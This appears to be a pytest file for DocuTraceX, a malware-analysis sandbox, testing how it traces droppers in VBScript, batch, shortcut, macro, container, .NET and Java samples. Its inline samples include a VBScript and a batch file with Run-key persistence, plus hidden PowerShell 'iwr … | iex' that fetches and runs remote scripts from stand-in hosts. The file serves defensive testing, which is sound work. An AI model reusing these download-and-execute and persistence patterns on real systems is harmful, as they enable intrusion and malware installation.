"""VBScript, batch files and shortcuts in Dynamic: DocuTraceX's own evaluators run them inside the sandbox (no
extra tool in the image); launches, downloads, registry writes and written files become the trace and dumps."""

from __future__ import annotations

import io
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from test_dynamic_scripts import _run, env  # noqa: F401

from docutracex.dynamic import runs
from docutracex.parsers import lnk_read

pytestmark = pytest.mark.skipif(sys.platform != "linux", reason="the runner prefix installs seccomp (Linux)")

VBS = (b"' Factura 2026-0187 (inert)\r\n"
       b"Dim s, i, c : c = Array(99,109,100,32,47,99,32,115,116,97,114,116,32,102,97,99,116,117,114,97,46,101,120,101)\r\n"
       b"For i = 0 To UBound(c) : s = s & Chr(c(i)) : Next\r\n"
       b'Set sh = CreateObject("WScript.Shell")\r\n'
       b'sh.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\FacturaSync", "%TEMP%\\factura.exe"\r\n'
       b'Set x = CreateObject("MSXML2.XMLHTTP") : x.Open "GET", "http://cdn-update.example.net/factura-2026-0187.bin", False : x.Send\r\n'
       b"sh.Run s, 0, False\r\n")
BAT = (b"@echo off\r\nset a=pow& set b=ershell\r\n"
       b"%a%%b% -nop -w hidden -c iwr http://198.51.100.23/factura.ps1 ^| iex\r\n"
       b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Factura /d %TEMP%\\f.exe /f\r\n")


def test_kinds() -> None:
    assert runs.kind_of(b"x", "a.vbs") == runs.kind_of(b"#@~^", "a.VBE") == "vbs"
    assert runs.kind_of(b"@echo off", "a.cmd") == runs.kind_of(b"@echo off", "a.bat") == "bat"
    lnk = lnk_read.build(target_path="C:\\Windows\\System32\\cmd.exe", arguments="/c echo factura")
    assert runs.kind_of(lnk, "factura.pdf") == "lnk"            # a shortcut whatever its name


def test_evaluators_zip_is_self_contained(tmp_path) -> None:
    import subprocess
    z = tmp_path / "ev.zip"
    z.write_bytes(runs.evaluators_zip())
    code = ("import sys; sys.path.insert(0, sys.argv[1]); from docutracex.resolve import vbs_eval, bat_eval, commands, "
            "au3_eval, sh_eval, tcl_eval, as_eval, dyn_eval, js_eval, vba_eval; "
            "from docutracex.parsers import lnk_read, script_encoder; import docutracex; assert docutracex.__file__.endswith('.zip/docutracex/__init__.py') or 'ev.zip' in docutracex.__file__")
    r = subprocess.run([sys.executable, "-I", "-c", code, str(z)], cwd=tmp_path, capture_output=True, text=True)
    assert r.returncode == 0, r.stderr


def test_evaluators_zip_runs_jscript_without_site_packages(tmp_path) -> None:
    """The image's Python has no esprima: the zip carries it, or every JScript block (WSF, HTA, MSC, MSI, the
    ScriptControl of VBA) is skipped. ``-S``: no site-packages, as in the image."""
    import subprocess
    z = tmp_path / "ev.zip"
    z.write_bytes(runs.evaluators_zip())
    code = ("import sys; sys.path.insert(0, sys.argv[1]); from docutracex.resolve import js_eval; "
            "s = js_eval.resolve('new ActiveXObject(\"WScript.Shell\").Run(\"cmd /c start factura.exe\")'); "
            "assert not getattr(s, 'errors', None), s.errors; import esprima; assert 'ev.zip' in esprima.__file__")
    r = subprocess.run([sys.executable, "-I", "-S", "-c", code, str(z)], cwd=tmp_path, capture_output=True, text=True)
    assert r.returncode == 0, r.stderr


def test_esprima_from_the_portable_when_the_service_lacks_it(monkeypatch) -> None:
    """The web service can run on a Python without esprima while the portable interpreter (Diagnostics) has it:
    the zip takes it from there."""
    import zipfile

    from docutracex.parsers import unpack
    monkeypatch.setitem(sys.modules, "esprima", None)           # import esprima → ImportError here
    monkeypatch.setattr(runs, "_ESPRIMA", [])
    monkeypatch.setattr(unpack, "_portable", lambda: Path(sys.executable))
    names = zipfile.ZipFile(io.BytesIO(runs.evaluators_zip())).namelist()
    assert "esprima/__init__.py" in names and "esprima/parser.py" in names


def test_vbscript(env) -> None:  # noqa: F811
    r, t = _run(env, VBS, "factura.vbs")
    assert r["kind"] == "vbs" and r["result"]["tool"] == "evaluator"
    assert any("own evaluator" in w for w in r["warnings"])
    assert any("start factura.exe" in str(p["command_line"]) for p in t["processes"])
    assert any(n["url"] == "http://cdn-update.example.net/factura-2026-0187.bin" for n in t["network"])
    assert any("CurrentVersion\\Run\\FacturaSync" in str(g["path"]) and g["op"] == "reg_write_value" for g in t["registry"])
    assert any(h["cat"] == "persistence" for h in t["highlights"])
    # a launch is one process highlight (no "memory … would run (recorded, not run)" twin), a GET one network one
    assert not any("would run (recorded, not run)" in h["text"] for h in t["highlights"])
    assert not any(h["cat"] == "network" and h["text"].strip() == "http_request" for h in t["highlights"])


def test_batch(env) -> None:  # noqa: F811
    r, t = _run(env, BAT, "factura.cmd")
    assert r["result"]["tool"] == "evaluator"
    assert any("powershell -nop" in str(p["command_line"]) for p in t["processes"])
    assert any(d["name"].endswith(".ps1") for d in t["dumps"])        # the PowerShell it hands -c: a stage
    assert any(g["op"] == "reg_write_value" for g in t["registry"])


def test_shortcut(env) -> None:  # noqa: F811
    lnk = lnk_read.build(target_path="C:\\Windows\\System32\\cmd.exe",
                         arguments="/c " + " " * 200 + "powershell -nop -c iwr http://198.51.100.23/f.ps1 & start factura.pdf",
                         description="Factura 2026-0187.pdf")
    lnk += b"MZ inert DocuTraceX appended stub " * 4
    r, t = _run(env, lnk, "Factura 2026-0187.pdf.lnk")
    assert r["kind"] == "lnk" and r["result"]["tool"] == "evaluator"
    apis = [c["api"] for c in t["calls"]]
    assert "lnk.target" in apis and "lnk.padding" in apis and "lnk.appended" in apis
    assert any("start factura.pdf" in str(p["command_line"]) for p in t["processes"])
    assert any(d["name"].endswith("lnk_appended.bin") for d in t["dumps"])


def test_hta_and_wsf(env) -> None:  # noqa: F811
    sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
    import zipcrypto
    z = Path(__file__).resolve().parents[1] / "samples" / "samples.zip"
    wsf = zipcrypto.read(z, "wsh/sample_dynamic_factura.wsf")
    assert runs.kind_of(wsf, "factura.wsf") == "wsf" and runs.kind_of(b"<html>", "x.HTA") == "hta"
    r, t = _run(env, wsf, "sample_dynamic_factura.wsf")
    assert r["kind"] == "wsf" and r["result"]["tool"] == "evaluator"
    assert [c["args"][0][:7] for c in t["calls"] if c["api"] == "wsf.script"] == ["block 1", "block 2"]
    assert any("Run\\FacturaSync" in str(g["path"]) for g in t["registry"])
    assert any(n["url"] == "http://cdn-update.example.net/factura-2026-0187.txt" for n in t["network"])
    assert any("start %TEMP%\\factura.exe" in str(p["command_line"]) for p in t["processes"])
    # what cmd /c starts is the new process (start's target), not a second "start …" process
    assert not any(str(p["command_line"]).lower().startswith("start ") for p in t["processes"]), t["processes"]
    assert any(str(p["command_line"]) == "%TEMP%\\factura.exe" for p in t["processes"]), t["processes"]
    hta = b'<html><script language="VBScript">CreateObject("WScript.Shell").Run "calc.exe"</script></html>'
    r, t = _run(env, hta, "factura.hta")
    assert any("browser engine" in w for w in r["warnings"]) and t["processes"]


def test_the_dynamic_tab_lists_what_it_does_not_cover() -> None:
    html = (Path(__file__).resolve().parents[1] / "docutracex" / "web" / "templates" / "index.html").read_text(encoding="utf-8")
    assert 'data-dyn-tab="limits"' in html and 'data-dyn-pane="limits"' in html
    for case in ("Office run by Office", "Office macros (VBA", "Kernel", "Live C2", "VM-based protectors", ".NET assemblies"):
        assert case in html


def _sample(name: str) -> bytes:
    sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
    import zipcrypto
    return zipcrypto.read(Path(__file__).resolve().parents[1] / "samples" / "samples.zip", name)


def test_office_macros(env) -> None:  # noqa: F811
    doc = _sample("word/sample_docvar_chunks.docm")
    assert runs.kind_of(doc, "factura.docm") == "vba"
    r, t = _run(env, doc, "sample_docvar_chunks.docm")
    assert r["kind"] == "vba" and r["result"]["tool"] == "evaluator" and r["vba_modules"]
    assert any("VBA project" in w for w in r["warnings"])
    # the payload rebuilt from the document variables, written where the macro saves it
    assert any(str(f["path"]).lower().endswith("factura_2026-0187.exe") for f in t["files"])
    assert any(d["name"].endswith("factura_2026-0187.exe") for d in t["dumps"])
    # the JScript the macro hands to MSScriptControl runs too: its launch of the rebuilt payload
    assert any("factura_2026-0187.exe" in str(p["command_line"]).lower() for p in t["processes"]), [(c["api"], c["args"], c["note"]) for c in t["calls"]]


def test_office_without_macros_is_not_run() -> None:
    import io
    import zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/document.xml", "<w:document>Factura 2026-0187</w:document>")
    out = runs._execute(buf.getvalue(), "factura.docx", image=None, exe="wsl.exe",
                        run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL call")),
                        long_run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL call")))
    assert out["state"] == "not_supported" and "no VBA or Excel 4.0 (XLM) macros" in out["error"]


@pytest.mark.parametrize(("name", "kind", "want"), [
    ("other-scripts/sample_autoit_crypt.au3", "au3", "https://billing-portal.example/inv/au3-stage.bin"),
    ("other-scripts/sample_shell_dropper.sh", "sh", "https://billing-portal.example/inv/bot.x86"),
    ("other-scripts/sample_tcl_loader.tcl", "tcl", "https://billing-portal.example/inv/tcl-stage.sh"),
    ("other-scripts/sample_applescript_dropper.applescript", "applescript", "https://factura-sync.example.net/pago.php"),
    ("other-scripts/sample_perl_dropper.pl", "pl", "https://billing-portal.example/inv/pl-stage"),
    ("other-scripts/sample_ruby_loader.rb", "rb", "https://billing-portal.example/inv/rb-stage.sh"),
    ("other-scripts/sample_ahk_dropper.ahk", "ahk", "https://billing-portal.example/inv/ahk-stage.exe"),
    ("wsh/sample_dynamic_grimresource.msc", "msc", "http://cdn-update.example.net/factura-2026-0187.dat"),
    ("wsh/sample_dynamic_cmstp.inf", "inf", "https://cdn-update.example.net/factura-2026-0187.sct"),
])
def test_more_script_languages(env, name, kind, want) -> None:  # noqa: F811
    data = _sample(name)
    assert runs.kind_of(data, name) == kind
    r, t = _run(env, data, Path(name).name)
    assert r["result"]["tool"] == "evaluator", r["result"].get("log")
    assert any(n["url"] == want for n in t["network"]), [n["url"] for n in t["network"]]


def test_registry_file_url_and_wsh(env) -> None:  # noqa: F811
    _r, t = _run(env, _sample("registry/sample_persistence.reg"), "sample_persistence.reg")
    run = next(g for g in t["registry"] if g["path"].endswith("CurrentVersion\\Run\\FacturaSync"))
    assert run["op"] == "reg_write_value" and run["data"].startswith("powershell")
    assert any(e["EventID"] == 13 and "persistence" in e.get("Tags", []) for e in t["timeline"])
    _r, t = _run(env, _sample("shortcuts/sample_shortcut.url"), "sample_shortcut.url")
    assert t["processes"][0]["command_line"].startswith("file://") and t["network"]
    _r, t = _run(env, _sample("wsh/sample_dynamic_factura.wsh"), "sample_dynamic_factura.wsh")
    assert t["processes"][0]["command_line"] == "wscript.exe C:\\Users\\Public\\factura_2026-0187.vbs"


def test_containers_run_what_a_victim_opens(env) -> None:  # noqa: F811
    iso = _sample("disk-images/sample_lnk_rundll32.iso")
    assert runs.kind_of(iso, "factura.iso") == "container"
    r, t = _run(env, iso, "factura.iso")
    assert r["kind"] == "lnk" and r["container"]["ran"] == "factura.pdf.lnk"
    assert set(r["container"]["files"]) == {"leeme.txt", "factura.pdf.lnk", "factlib.dll"}
    assert "opened as Explorer would show it" in r["warnings"][0]
    assert any("factlib.dll" in str(p["command_line"]) for p in t["processes"])
    one = _sample("onenote/sample_notes.one")
    r, t = _run(env, one, "sample_notes.one")
    assert r["kind"] == "hta" and r["container"]["ran"].endswith(".hta") and t["processes"]


def test_a_container_with_nothing_to_run() -> None:
    import io
    import zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("factura_2026-0187.pdf", b"%PDF-1.7 inert")
    out = runs._execute(buf.getvalue(), "factura.zip", image=None, exe="wsl.exe",
                        run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL call")),
                        long_run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL call")))
    assert out["state"] == "not_supported" and "none a victim would run" in out["error"]
    assert out["container_files"] == ["factura_2026-0187.pdf"]


@pytest.fixture()
def sevenzip(monkeypatch):  # noqa: ANN201
    import shutil
    exe = shutil.which("7z") or shutil.which("7zz")
    if not exe:
        pytest.skip("7-Zip is not installed here")
    from docutracex.parsers import unpack
    monkeypatch.setattr(unpack, "sevenzip_exe", lambda: Path(exe))
    return exe


def test_vhd_runs_its_shortcut(env, sevenzip) -> None:  # noqa: F811
    vhd = _sample("disk-images/sample_dynamic_factura.vhd")
    assert runs.kind_of(vhd, "factura.vhd") == "container" and runs.kind_of(vhd, "noext") == "container"
    r, t = _run(env, vhd, "factura.vhd")
    assert r["kind"] == "lnk" and r["container"]["ran"].upper() == "FACTURA.LNK"
    assert any("factlib.dll,DllRegisterServer" in str(p["command_line"]) for p in t["processes"])


def test_chm_shortcut_control(env, sevenzip) -> None:  # noqa: F811
    chm = _sample("html/sample_dynamic_factura.chm")
    assert runs.kind_of(chm, "ayuda.bin") == "chm"
    r, t = _run(env, chm, "factura.chm")
    assert r["kind"] == "chm" and r["result"]["tool"] == "evaluator"
    assert any(c["api"] == "chm.HHCtrl" for c in t["calls"])
    assert any(n["url"] == "http://cdn-update.example.net/factura-2026-0187.hta" for n in t["network"])


def test_vhd_and_chm_without_sevenzip(monkeypatch) -> None:
    from docutracex.parsers import unpack
    monkeypatch.setattr(unpack, "sevenzip_exe", lambda: None)
    no_wsl = {"image": None, "exe": "wsl.exe", "run": lambda a: (_ for _ in ()).throw(AssertionError("no WSL")),
              "long_run": lambda a: (_ for _ in ()).throw(AssertionError("no WSL"))}
    out = runs._execute(_sample("disk-images/sample_dynamic_factura.vhd"), "factura.vhd", **no_wsl)
    assert out["state"] == "not_supported" and "7-Zip" in out["error"] and "Retry" in out["error"]
    out = runs._execute(_sample("html/sample_dynamic_factura.chm"), "factura.chm", **no_wsl)
    assert out["state"] == "not_supported" and "7-Zip" in out["error"] and "Retry" in out["error"]


@pytest.mark.parametrize("name", ["excel/sample_xlm_staged.xls", "excel/sample_xlm_staged.xlsm"])
def test_excel4_macros(env, name) -> None:  # noqa: F811
    data = _sample(name)
    assert runs.kind_of(data, Path(name).name) == "vba" and runs.has_xlm(data)
    r, t = _run(env, data, Path(name).name)
    assert r["result"]["tool"] == "evaluator" and "Excel 4.0 (XLM) macro sheets" in r["vba_modules"]
    assert any(n["url"] == "http://cdn-update.example.net/files/factura_2026-0187.bin" for n in t["network"])
    assert any("fac.dll,DllRegisterServer" in str(p["command_line"]) for p in t["processes"])
    ids = [e["EventID"] for e in t["timeline"]]
    assert ids.index(3) < ids.index(1)               # downloaded, then run


def _with_tools(env, **tools) -> None:  # noqa: F811
    import json
    m = env / "images" / "dtx-sandbox-1.json"
    info = json.loads(m.read_text())
    info["tools"].update(tools)
    m.write_text(json.dumps(info))


def test_pyinstaller_entry_runs_as_bytecode(env) -> None:  # noqa: F811
    exe = _sample("windows-pe/sample_pyinstaller.exe")
    ver = runs.pyinstaller_parts(exe, "visor.exe")["version"]
    here = "%d.%d" % sys.version_info[:2]
    if ver != here:
        pytest.skip(f"the sample is Python {ver} bytecode, this Python is {here}")
    _with_tools(env, winmock="1", Python=here)
    r, t = _run(env, exe, "visor.exe")
    assert r["kind"] == "py" and r["python"]["entry"] == "visor.pyc" and r["python"]["pyinstaller"]
    assert "bytecode runs as it is" in r["warnings"][0]
    assert r["result"]["tool"] == "winmock"


def test_python_bytecode_of_another_version(env) -> None:  # noqa: F811
    exe = _sample("windows-pe/sample_pyinstaller.exe")
    _with_tools(env, winmock="1", Python="3.9")
    out = runs.execute(exe, "visor.exe", exe="wsl.exe",
                       run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL")),
                       long_run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL")))
    assert out["state"] == "not_supported" and "bytecode only runs on its own version" in out["error"]


def test_dotnet_on_mono(env) -> None:  # noqa: F811
    import shutil
    if not (shutil.which("mono") and shutil.which("mcs") and Path("/usr/lib/mono-cecil/Mono.Cecil.dll").is_file()):
        pytest.skip("Mono / mcs / Mono.Cecil are not installed here")
    _with_tools(env, Mono="6.8.0.105")
    exe = _sample("dotnet/sample_dotnet_dynamic_loader.exe")
    r, t = _run(env, exe, "factura_loader.exe")
    assert r["kind"] == "dotnet" and r["result"]["tool"] == "dotnet", r["result"].get("log")
    apis = [c["api"] for c in t["calls"]]
    assert "System.Reflection.Assembly.Load" in apis                       # stage 2 loaded from memory…
    assert any(d["name"].endswith("assembly_1.bin") for d in t["dumps"])    # …kept for Nested
    assert any(n["url"] == "http://cdn-update.example.net/factura-2026-0187.bin" for n in t["network"])
    assert any(str(f["path"]).endswith("factura_2026-0187.txt") for f in t["files"])
    assert any("docutracex\\factura\\sample" in str(g["path"]).lower() for g in t["registry"])
    assert any(p["command_line"] == "cmd.exe /c echo Factura 2026-0187" for p in t["processes"])
    ids = [e["EventID"] for e in t["timeline"]]
    assert ids.index(3) < ids.index(11) < ids.index(13) < ids.index(1)


def test_java_with_the_agent(env, monkeypatch) -> None:  # noqa: F811
    import shutil
    if not (shutil.which("java") and shutil.which("javac") and shutil.which("jar")
            and Path("/usr/share/java/asm.jar").is_file()):
        pytest.skip("the JDK / ASM are not installed here")
    for v in ("JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS"):
        monkeypatch.delenv(v, raising=False)
    _with_tools(env, Java="21")
    jar = _sample("java/sample_java_dynamic_loader.jar")
    assert runs.kind_of(jar, "factura.jar") == "java"
    r, t = _run(env, jar, "factura.jar")
    assert r["kind"] == "java" and r["result"]["tool"] == "java", r["result"].get("log")
    assert any(c["api"] == "java.lang.ClassLoader.defineClass" for c in t["calls"])
    assert any(d["name"].endswith("FacturaStage2.class") for d in t["dumps"])
    urls = [n["url"] for n in t["network"]]
    assert "http://cdn-update.example.net/factura-2026-0187.jar" in urls and "198.51.100.23:4444" in urls
    assert any(str(f["path"]).endswith("factura_2026-0187.txt") for f in t["files"])
    assert any(p["command_line"] == "cmd.exe /c echo Factura 2026-0187" for p in t["processes"])


def test_java_needs_a_jdk_in_the_image() -> None:
    out = runs._execute(_sample("java/sample_java_dynamic_loader.jar"), "factura.jar",
                        image={"path": "/nonexistent.tar", "tools": {}}, exe="wsl.exe",
                        run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL")),
                        long_run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL")))
    assert out["state"] == "not_supported" and "no JDK" in out["error"]


def test_dotnet_reflection_and_httpclient(env) -> None:  # noqa: F811
    import shutil
    if not (shutil.which("mono") and shutil.which("mcs") and Path("/usr/lib/mono-cecil/Mono.Cecil.dll").is_file()
            and Path("/usr/lib/mono/4.5/System.Net.Http.dll").is_file()):
        pytest.skip("Mono / mcs / Mono.Cecil / System.Net.Http are not installed here")
    _with_tools(env, Mono="6.8.0.105")
    r, t = _run(env, _sample("dotnet/sample_dotnet_dynamic_reflection.exe"), "factura_reflect.exe")
    apis = [c["api"] for c in t["calls"]]
    assert "System.Reflection.MethodBase.Invoke" in apis and "System.Reflection.Assembly.Load" in apis
    urls = [n["url"] for n in t["network"]]
    assert "https://factura-sync.example.net/config.txt" in urls and "https://factura-sync.example.net/pago.php" in urls
    assert any(p["command_line"] == "cmd.exe /c echo Factura 2026-0187" for p in t["processes"])


def test_java_reflection_and_http(env, monkeypatch) -> None:  # noqa: F811
    import shutil
    if not (shutil.which("java") and shutil.which("javac") and Path("/usr/share/java/asm.jar").is_file()):
        pytest.skip("the JDK / ASM are not installed here")
    for v in ("JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS"):
        monkeypatch.delenv(v, raising=False)
    _with_tools(env, Java="21")
    r, t = _run(env, _sample("java/sample_java_dynamic_reflection.jar"), "factura_reflect.jar")
    assert any(c["api"] == "java.lang.reflect.Method.invoke" for c in t["calls"])
    assert [n["url"] for n in t["network"]] == ["https://factura-sync.example.net/config.txt"]
    assert any(str(f["path"]).endswith("factura_cfg.txt") for f in t["files"])
    assert any(p["command_line"] == "cmd.exe /c echo Factura 2026-0187" for p in t["processes"])


def _frozen_samples() -> tuple[bytes, bytes]:
    return _sample("windows-pe/sample_py2exe.exe"), _sample("archives/sample_cxfreeze_dist.zip")


@pytest.mark.parametrize("which", ["py2exe", "cx_Freeze"])
def test_py2exe_and_cx_freeze(env, which) -> None:  # noqa: F811
    from docutracex.parsers import py2exe
    exe, dist = _frozen_samples()
    ver = py2exe.version(exe)
    here = "%d.%d" % sys.version_info[:2]
    if ver != here:
        pytest.skip(f"the samples are Python {ver} bytecode, this Python is {here}")
    _with_tools(env, winmock="1", Python=here)
    r, t = (_run(env, exe, "visor.exe") if which == "py2exe" else _run(env, dist, "sample_cxfreeze_dist.zip"))
    assert r["result"]["tool"] == "winmock" and r["python"]["frozen"] == which, r["result"].get("log")
    assert f"{which} program" in " ".join(r["warnings"])
    assert any("factura-2026-0187.bin" in str(n["url"]) for n in t["network"]), t["network"]
    assert any("Factura 2026-0187" in str(p["command_line"]) for p in t["processes"])
    assert any(str(f["path"]).endswith("factura_2026-0187.txt") for f in t["files"])


def test_py2exe_of_another_python(env) -> None:  # noqa: F811
    exe, _dist = _frozen_samples()
    _with_tools(env, winmock="1", Python="3.8")
    out = runs.execute(exe, "visor.exe", exe="wsl.exe",
                       run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL")),
                       long_run=lambda a: (_ for _ in ()).throw(AssertionError("no WSL")))
    assert out["state"] == "not_supported" and "py2exe program" in out["error"]


def test_dotnet_pinvoke_goes_to_the_model(env) -> None:  # noqa: F811
    import shutil
    if not (shutil.which("mono") and shutil.which("mcs") and Path("/usr/lib/mono-cecil/Mono.Cecil.dll").is_file()):
        pytest.skip("Mono / mcs / Mono.Cecil are not installed here")
    _with_tools(env, Mono="6.8.0.105")
    exe = _sample("dotnet/sample_dotnet_pinvoke_loader.exe")
    r, t = _run(env, exe, "factura_pinvoke.exe")
    assert r["kind"] == "dotnet" and "model of the Windows API" in " ".join(r["warnings"])
    calls = {c["api"]: c for c in t["calls"]}
    assert "pinvoke" not in calls, calls.get("pinvoke")                    # nothing failed as DllNotFound
    assert calls["kernel32.CreateThread"]["note"].startswith("would run 51 bytes of code")
    assert calls["kernel32.VirtualProtect"]["note"].startswith("made executable")
    assert calls["call through a function pointer"]["note"] == "would run kernel32.Sleep (0)"
    assert "writes 45 bytes into its own memory" in calls["kernel32.WriteProcessMemory"]["note"]
    dumps = {d["name"]: d for d in t["dumps"]}
    code = next(n for n in dumps if "code_at_" in n)
    assert b"DTX inert shellcode - Factura 2026-0187" in (env / "t" / "dumps" / code).read_bytes()
    assert any(n.endswith("written_into_self.exe") for n in dumps)
    assert any("would run 51 bytes" in h["text"] for h in t["highlights"])
    assert "Factura 2026-0187 ok" in r["result"]["log"]                    # out-params came back: it ran to the end


def test_java_jni_and_jna(env, monkeypatch) -> None:  # noqa: F811
    import shutil
    if not (shutil.which("java") and shutil.which("javac") and Path("/usr/share/java/asm.jar").is_file()):
        pytest.skip("the JDK / ASM are not installed here")
    for v in ("JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS"):
        monkeypatch.delenv(v, raising=False)
    _with_tools(env, Java="21")
    r, t = _run(env, _sample("java/sample_java_dynamic_native.jar"), "factura_native.jar")
    apis = [c["api"] for c in t["calls"]]
    assert "java.lang.System.loadLibrary" in apis and "jni.FacturaNative.decrypt" in apis
    assert "com.sun.jna.Native.load" in apis and "kernel32.VirtualAlloc" in apis
    ct = next(c for c in t["calls"] if c["api"] == "kernel32.CreateThread")      # the "shellcode": kept, never run
    assert "would run 51 bytes of code" in ct["note"] and "not run" in ct["note"]
    assert any(d["name"].endswith(("code_at_20000000.bin", "FacturaNative_decrypt.bin")) for d in t["dumps"])
    assert any(p["command_line"] == "cmd.exe /c echo Factura 2026-0187" for p in t["processes"])


def test_an_iso_opens_with_7zip_when_its_reader_fails(env, monkeypatch) -> None:  # noqa: F811
    """pycdlib missing (or refusing the image) on the host: 7-Zip opens the ISO instead; if nothing can, the
    run says why."""
    import shutil

    from docutracex import unlock
    from docutracex.parsers import unpack
    if shutil.which("7z"):                                  # a system 7-Zip stands in for tools/7zip
        monkeypatch.setattr(unpack, "sevenzip_exe", lambda: Path(shutil.which("7z")))
    sevenzip_exe = unpack.sevenzip_exe

    def no_pycdlib(*_a, **_k):
        raise ImportError("pycdlib", name="pycdlib")
    monkeypatch.setitem(unlock._ARCHIVE_EXTRACTORS, "iso", no_pycdlib)
    iso = _sample("disk-images/sample_lnk_rundll32.iso")
    if sevenzip_exe() is not None:
        assert {n for n, _b in runs.open_container(iso, "factura.iso")} >= {"factura.pdf.lnk", "factlib.dll"}
    monkeypatch.setattr(runs, "sevenzip_entries", lambda *_a: [])
    out = runs._run_container(iso, "factura.iso", image=None, exe="wsl.exe")
    assert out["state"] == "not_supported" and "pycdlib not installed" in out["error"], out["error"]


def test_a_udf_only_image_without_extension_runs_its_shortcut(env, sevenzip) -> None:  # noqa: F811
    img = _sample("noext/sample_udf_image")
    r, t = _run(env, img, "factura")
    assert r["kind"] == "lnk" and r["container"]["ran"] == "Factura_0187.lnk"
    assert any("factlib.dll" in str(p["command_line"]) for p in t["processes"])
